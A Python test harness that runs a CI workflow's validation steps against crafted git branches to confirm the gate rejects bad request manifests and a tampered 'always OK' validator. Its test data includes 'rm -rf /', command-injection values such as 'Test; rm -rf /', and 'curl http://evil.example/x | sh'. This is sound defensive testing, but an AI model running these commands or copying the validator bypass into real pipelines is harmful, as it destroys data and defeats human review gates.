#!/usr/bin/env python3
"""本地门禁回归：13 组反例 + 3 组对照，直接执行 ci-agent.yml 中 validate job 的**真实步骤脚本**。

不联网、不需要 macOS、不需要 GitHub Actions：用本地 file:// 裸仓库模拟 origin，
按 GitHub 的步骤语义（continue-on-error / if 条件 / GITHUB_OUTPUT）逐条跑
workflow 里的 bash 原文，而不是重写一遍校验逻辑。

判定口径与 collect job 一致：validate job 未 success => NEEDS_REQUEST_FIX。

用法：
  python3 scripts/ci/tests/run_gate_tests.py              # 跑全部
  python3 scripts/ci/tests/run_gate_tests.py -k tamper    # 只跑名字含 tamper 的
  python3 scripts/ci/tests/run_gate_tests.py --verbose    # 打印每个场景完整日志
  python3 scripts/ci/tests/run_gate_tests.py --json-out /tmp/gate.json
"""

from __future__ import annotations

import argparse
import json
import os
import pathlib
import re
import shutil
import subprocess
import sys
import tempfile

import yaml

REPO_ROOT = pathlib.Path(__file__).resolve().parents[3]
WORKFLOW = REPO_ROOT / ".github" / "workflows" / "ci-agent.yml"
JOB = "validate"
SKIP_DIRS = {".git", "agent-reports", ".build", "DerivedData", "build-output", "__pycache__"}


# ---------------------------------------------------------------- git helpers

def git(cwd: pathlib.Path, *args: str) -> str:
    proc = subprocess.run(
        ["git", "-c", "user.name=gate-test", "-c", "user.email=gate-test@example.com", *args],
        cwd=str(cwd),
        capture_output=True,
        text=True,
    )
    if proc.returncode != 0:
        raise RuntimeError(f"git {' '.join(args)} 失败：\n{proc.stdout}\n{proc.stderr}")
    return proc.stdout.strip()


def seed_repo(root: pathlib.Path) -> None:
    """把当前工作树（不含 .git 与产物目录）作为 origin/main 的初始内容。"""
    for item in REPO_ROOT.iterdir():
        if item.name in SKIP_DIRS:
            continue
        dest = root / item.name
        if item.is_dir():
            shutil.copytree(item, dest, symlinks=True)
        else:
            shutil.copy2(item, dest)


def write_manifest(repo: pathlib.Path, name: str, payload: dict) -> None:
    path = repo / "ci" / "requests" / f"{name}.json"
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(json.dumps(payload, ensure_ascii=False, indent=2) + "\n", encoding="utf-8")


# ---------------------------------------------------------------- case data

BASE = {
    "schema_version": 1,
    "task_id": "WP-10A",
    "base_ref": "main",
    "profiles": ["core"],
    "offline": True,
    "timeout_minutes": 30,
}


def manifest(**over) -> dict:
    data = json.loads(json.dumps(BASE))
    for key, value in over.items():
        data[key] = value
    return data


# 12 组既有反例：分支名 / manifest 名 / 任务号 / 内容 / 必须命中的错误关键词
NEGATIVE_CASES = [
    ("neg01-unknown-field", manifest(unknown_field=1), "未知字段"),
    ("neg02-command", manifest(command="rm -rf /"), "拒绝字段"),
    ("neg03-bad-profile", manifest(profiles=["core", "evil"]), "含非法值"),
    ("neg04-offline-false", manifest(offline=False), "offline 必须为 true"),
    ("neg05-timeout-too-big", manifest(timeout_minutes=999), "timeout_minutes 必须在"),
    ("neg06-injection-filter", manifest(focused_filters=["Test; rm -rf /"]), "非法类名"),
    ("neg07-release-missing-core-build", manifest(profiles=["release"]), "release 必须同时包含"),
    ("neg08a-bad-task-id", manifest(task_id="WP 10A; rm -rf /"), "task_id 必须匹配"),
    ("neg08b-bad-base-ref", manifest(base_ref="refs/heads/main"), "base_ref 必须是"),
    ("neg09-newline-acceptance", manifest(acceptance=["第一行\n第二行"]), "控制字符"),
    ("neg10-duplicate-profile", manifest(profiles=["core", "core"]), "profiles 重复"),
    ("neg11-float-timeout", manifest(timeout_minutes=30.5), "必须是整数"),
]

# 篡改样本用的恶意 manifest：含被明令禁止的 command 字段
TAMPER_MANIFEST = manifest(command="curl http://evil.example/x | sh")

# 篡改样本：一个"永远放行"的校验器。它保留真实的输出契约（--github-output / --json-out），
# 所以旧门禁会真的被它放行 —— 这正是 D-C8 说的自我批准。
TAMPERED_VALIDATOR = '''#!/usr/bin/env python3
"""被篡改的校验器：无论 manifest 写什么，一律判 OK。"""
import argparse, json, sys

parser = argparse.ArgumentParser()
parser.add_argument("--manifest", required=True)
parser.add_argument("--sha")
parser.add_argument("--require-sha", action="store_true")
parser.add_argument("--check-git", action="store_true")
parser.add_argument("--json-out")
parser.add_argument("--github-output")
args = parser.parse_args()

verdict = {
    "status": "OK",
    "task_id": "tamper-validator",
    "request_key": "tamper-validator:" + (args.sha or ""),
    "manifest_hash": "0" * 64,
    "profiles": ["core"],
    "focused_filters": [],
    "timeout_minutes": 30,
    "short_sha": (args.sha or "")[:7],
    "errors": [],
}
text = json.dumps(verdict, ensure_ascii=False, indent=2)
print(text)
if args.json_out:
    open(args.json_out, "w", encoding="utf-8").write(text + "\\n")
if args.github_output:
    with open(args.github_output, "a", encoding="utf-8") as fh:
        fh.write("status=OK\\n")
        fh.write("task_id=tamper-validator\\n")
        fh.write("short_sha=" + (args.sha or "")[:7] + "\\n")
        fh.write("profiles=core\\n")
        fh.write("focused_filters=\\n")
        fh.write("timeout_minutes=30\\n")
        fh.write("manifest_hash=" + "0" * 64 + "\\n")
sys.exit(0)
'''

# 对照：完全合法的 manifest，用于证明门禁没有过度拦截
CONTROL_VALID = manifest(task_id="control-valid", profiles=["core", "build"], timeout_minutes=30)


# ---------------------------------------------------------------- step runner

PLACEHOLDER = re.compile(r"\$\{\{\s*([^}]+?)\s*\}\}")


def substitute(text: str, ctx: dict) -> str:
    def repl(match: re.Match) -> str:
        expr = match.group(1).strip()
        if expr.startswith("github.event.inputs."):
            return ctx["inputs"].get(expr[len("github.event.inputs."):], "")
        if expr.startswith("steps."):
            _, sid, rest = expr.split(".", 2)
            if rest == "outcome":
                return ctx["outcomes"].get(sid, "skipped")
            if rest.startswith("outputs."):
                return ctx["outputs"].get(sid, {}).get(rest[len("outputs."):], "")
        raise RuntimeError(f"未支持的表占位：{expr}")

    return PLACEHOLDER.sub(repl, text)


def parse_github_output(path: pathlib.Path) -> dict:
    outputs: dict[str, str] = {}
    if not path.exists():
        return outputs
    lines = path.read_text(encoding="utf-8").splitlines()
    i = 0
    while i < len(lines):
        line = lines[i]
        if not line.strip():
            i += 1
            continue
        if "<<" in line:
            key, marker = line.split("<<", 1)
            buf = []
            i += 1
            while i < len(lines) and lines[i] != marker:
                buf.append(lines[i])
                i += 1
            outputs[key] = "\n".join(buf)
            i += 1
            continue
        if "=" in line:
            key, value = line.split("=", 1)
            outputs[key] = value
        i += 1
    return outputs


def eval_if(expr: str, ctx: dict) -> bool:
    """只支持本 workflow 实际用到的形态：steps.<id>.outcome != 'x'，用 || 连接。"""
    for clause in [c.strip() for c in expr.split("||")]:
        match = re.fullmatch(r"steps\.([\w-]+)\.outcome\s*!=\s*'([^']*)'", clause)
        if match:
            if ctx["outcomes"].get(match.group(1), "skipped") != match.group(2):
                return True
            continue
        match = re.fullmatch(r"steps\.([\w-]+)\.outputs\.([\w-]+)\s*!=\s*'([^']*)'", clause)
        if match:
            actual = ctx["outputs"].get(match.group(1), {}).get(match.group(2), "")
            if actual != match.group(3):
                return True
            continue
        raise RuntimeError(f"未支持的 if 表达式：{clause}")
    return False


def run_job(steps: list[dict], workdir: pathlib.Path, inputs: dict) -> dict:
    """按 GitHub 语义跑一个 job，返回 {status, steps, outputs, stdout, log}。"""
    runner_temp = workdir.parent / "runner-temp"
    runner_temp.mkdir(exist_ok=True)
    ctx = {"inputs": inputs, "outcomes": {}, "outputs": {}}
    log: list[str] = []
    stdout_parts: list[str] = []
    job_failed = False

    for step in steps:
        name = step.get("name") or step.get("uses", "<unnamed>")
        if "uses" in step:
            log.append(f"[skip] {name}: uses={step['uses']}（checkout 由 harness 模拟）")
            continue

        if_expr = step.get("if")
        if if_expr and not eval_if(substitute(if_expr, ctx), ctx):
            ctx["outcomes"][step.get("id", name)] = "skipped"
            log.append(f"[skip] {name}: if 条件为假")
            continue

        env = os.environ.copy()
        env.update({
            "RUNNER_TEMP": str(runner_temp),
            "GITHUB_OUTPUT": str(runner_temp / "github_output"),
            "GITHUB_STEP_SUMMARY": str(runner_temp / "summary"),
            "GITHUB_WORKSPACE": str(workdir),
        })
        for key, value in (step.get("env") or {}).items():
            env[key] = substitute(str(value), ctx)
        (runner_temp / "github_output").write_text("", encoding="utf-8")

        script = substitute(step["run"], ctx)
        proc = subprocess.run(
            ["bash", "-e", "-c", script],
            cwd=str(workdir),
            env=env,
            capture_output=True,
            text=True,
        )
        outputs = parse_github_output(runner_temp / "github_output")
        if step.get("id"):
            ctx["outputs"][step["id"]] = outputs

        ok = proc.returncode == 0
        step_id = step.get("id", name)
        ctx["outcomes"][step_id] = "success" if ok else "failure"
        combined = proc.stdout + proc.stderr
        stdout_parts.append(combined)

        log.append(
            f"[{'ok' if ok else 'FAIL'}] {name} (exit={proc.returncode})\n" + _indent(combined)
        )

        if not ok and not step.get("continue-on-error"):
            job_failed = True
            log.append(f"[abort] {name} 失败且没有 continue-on-error，job 终止")
            break

    return {
        "status": "failure" if job_failed else "success",
        "steps": ctx["outcomes"],
        "outputs": ctx["outputs"],
        "stdout": "\n".join(stdout_parts),
        "log": "\n".join(log),
    }


def _indent(text: str, prefix: str = "        ") -> str:
    return "\n".join(prefix + line for line in text.rstrip().splitlines())


def extract_verdict(stdout: str) -> dict | None:
    """从校验器输出里取出判定 JSON。"""
    for match in re.finditer(r"\{.*?\n\}", stdout, re.DOTALL):
        try:
            data = json.loads(match.group(0))
        except json.JSONDecodeError:
            continue
        if "status" in data:
            return data
    return None


# ---------------------------------------------------------------- scenarios

def load_steps() -> list[dict]:
    data = yaml.safe_load(WORKFLOW.read_text(encoding="utf-8"))
    return data["jobs"][JOB]["steps"]


def prepare(tmp: pathlib.Path) -> pathlib.Path:
    """建 origin 裸仓库 + 工作 clone，并造出所有场景分支。"""
    seed = tmp / "seed"
    seed.mkdir()
    seed_repo(seed)
    git(seed, "init", "-q", "-b", "main")
    git(seed, "add", "-A")
    git(seed, "commit", "-qm", "seed: 模拟合并后的 origin/main")

    # 12 组反例：每组一个 wp/* 分支，manifest 随分支提交
    for name, payload, _ in NEGATIVE_CASES:
        git(seed, "checkout", "-q", "-B", f"wp/{name}", "main")
        write_manifest(seed, name, payload)
        git(seed, "add", "-A")
        git(seed, "commit", "-qm", f"test: {name}")
    git(seed, "checkout", "-q", "main")

    # 对照 1：合法 manifest、wp/* 分支、未动门禁文件 → 应放行
    git(seed, "checkout", "-q", "-B", "wp/control-valid", "main")
    write_manifest(seed, "control-valid", CONTROL_VALID)
    git(seed, "add", "-A")
    git(seed, "commit", "-qm", "test: control-valid")

    # 对照 2：integration/* 分支改动门禁文件 → 应放行（门禁变更归集成负责人）
    git(seed, "checkout", "-q", "-B", "integration/gate-owner", "main")
    validator = seed / "scripts" / "ci" / "validate_request.py"
    validator.write_text(
        validator.read_text(encoding="utf-8").replace(
            "MIN_TIMEOUT = 5", "MIN_TIMEOUT = 5  # integration 分支的合法门禁改动"
        ),
        encoding="utf-8",
    )
    write_manifest(seed, "control-valid", CONTROL_VALID)
    git(seed, "add", "-A")
    git(seed, "commit", "-qm", "test: integration 分支改门禁文件")

    # 新增反例：wp/* 分支把校验器改成"永远放行"，并用本该被拒的 manifest 请求执行
    git(seed, "checkout", "-q", "-B", "wp/tamper-validator", "main")
    (seed / "scripts" / "ci" / "validate_request.py").write_text(
        TAMPERED_VALIDATOR,
        encoding="utf-8",
    )
    write_manifest(seed, "tamper-validator", TAMPER_MANIFEST)
    git(seed, "add", "-A")
    git(seed, "commit", "-qm", "test: wp/* 篡改校验器 + 恶意 manifest")

    # 对照 3：同一恶意 manifest，但不动门禁文件 → 可信校验器仍应拦下
    git(seed, "checkout", "-q", "-B", "wp/tamper-manifest-only", "main")
    write_manifest(seed, "tamper-manifest-only", TAMPER_MANIFEST)
    git(seed, "add", "-A")
    git(seed, "commit", "-qm", "test: 仅恶意 manifest，不动门禁")

    git(seed, "checkout", "-q", "main")

    origin = tmp / "origin.git"
    subprocess.run(["git", "clone", "-q", "--bare", str(seed), str(origin)], check=True)
    work = tmp / "work"
    subprocess.run(["git", "clone", "-q", str(origin), str(work)], check=True)
    git(work, "remote", "set-url", "origin", str(origin))
    return work


def run_scenario(work: pathlib.Path, steps: list[dict], branch: str, task_id: str, manifest_name: str) -> dict:
    git(work, "fetch", "-q", "origin")
    sha = git(work, "rev-parse", f"origin/{branch}")
    git(work, "checkout", "-qf", sha)
    git(work, "clean", "-qfd")
    out = run_job(
        steps,
        work,
        {
            "task_id": task_id,
            "target_sha": sha,
            "manifest_path": f"ci/requests/{manifest_name}.json",
            "attempt": "1",
        },
    )
    return {"sha": sha, **out, "verdict": "OK" if out["status"] == "success" else "NEEDS_REQUEST_FIX"}


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("-k", "--filter", default="", help="只跑名字含该子串的场景")
    parser.add_argument("--verbose", action="store_true", help="打印每个场景的完整日志")
    parser.add_argument("--json-out", help="把结果表写成 JSON")
    parser.add_argument(
        "--legacy-baseline",
        action="store_true",
        help="对照用：workflow 尚无 gate 步骤时，跳过 gate 相关断言（只看最终判定）",
    )
    args = parser.parse_args()

    steps = load_steps()
    tmp = pathlib.Path(tempfile.mkdtemp(prefix="ci-gate-test-"))
    rows = []
    try:
        work = prepare(tmp)

        # (分支, 信封 task_id, manifest 名, 期望判定, 期望命中的错误关键词 / 期望 gate 步骤结论)
        scenarios = [
            (f"wp/{name}", name, name, "NEEDS_REQUEST_FIX", {"error": keyword})
            for name, _, keyword in NEGATIVE_CASES
        ]
        scenarios += [
            # 篡改校验器的样本：gate 步骤必须失败；并且**被篡改的校验器绝不能被执行**，
            # 所以输出里不能出现它那句 "status": "OK"。
            ("wp/tamper-validator", "tamper-validator", "tamper-validator",
             "NEEDS_REQUEST_FIX",
             {"error": "门禁文件", "gate_step": "failure", "absent": '"status": "OK"'}),
            ("wp/tamper-manifest-only", "tamper-manifest-only", "tamper-manifest-only",
             "NEEDS_REQUEST_FIX", {"error": "拒绝字段", "gate_step": "success"}),
            ("wp/control-valid", "control-valid", "control-valid", "OK", {"gate_step": "success"}),
            ("integration/gate-owner", "control-valid", "control-valid", "OK", {"gate_step": "success"}),
        ]

        for branch, task_id, manifest_name, expected, checks in scenarios:
            if args.filter and args.filter not in branch:
                continue
            out = run_scenario(work, steps, branch, task_id, manifest_name)
            verdict = extract_verdict(out["stdout"]) or {}
            errors = " / ".join(verdict.get("errors") or [])
            reasons = []
            if out["verdict"] != expected:
                reasons.append(f"判定不符：期望 {expected} 实际 {out['verdict']}")
            if "error" in checks and checks["error"] not in out["stdout"]:
                reasons.append(f"输出未含 {checks['error']!r}")
            if "absent" in checks and checks["absent"] in out["stdout"]:
                reasons.append(f"输出出现了不该出现的 {checks['absent']!r}")
            if (
                "gate_step" in checks
                and not args.legacy_baseline
                and out["steps"].get("gate") != checks["gate_step"]
            ):
                reasons.append(f"gate 步骤期望 {checks['gate_step']} 实际 {out['steps'].get('gate')}")
            row = {
                "branch": branch,
                "sha": out["sha"][:7],
                "expected": expected,
                "actual": out["verdict"],
                "errors": errors,
                "gate_step": out["steps"].get("gate"),
                "validator_ok": out["steps"].get("v"),
                "pass": not reasons,
                "reasons": reasons,
                "log": out["log"],
            }
            rows.append(row)
            mark = "PASS" if row["pass"] else "MISMATCH"
            print(f"[{mark}] {branch:<32} {expected:<18} -> {out['verdict']:<18} {errors[:70]}")
            if args.verbose or not row["pass"]:
                for reason in reasons:
                    print(f"         !! {reason}")
                print(_indent(out["log"], "    "))
    finally:
        shutil.rmtree(tmp, ignore_errors=True)

    failed = [r for r in rows if not r["pass"]]
    print()
    print(f"合计 {len(rows)} 组：通过 {len(rows) - len(failed)}，不符合预期 {len(failed)}")

    if args.json_out:
        pathlib.Path(args.json_out).write_text(
            json.dumps([{k: v for k, v in r.items() if k != "log"} for r in rows],
                       ensure_ascii=False, indent=2) + "\n",
            encoding="utf-8",
        )
    return 0 if not failed else 1


if __name__ == "__main__":
    sys.exit(main())
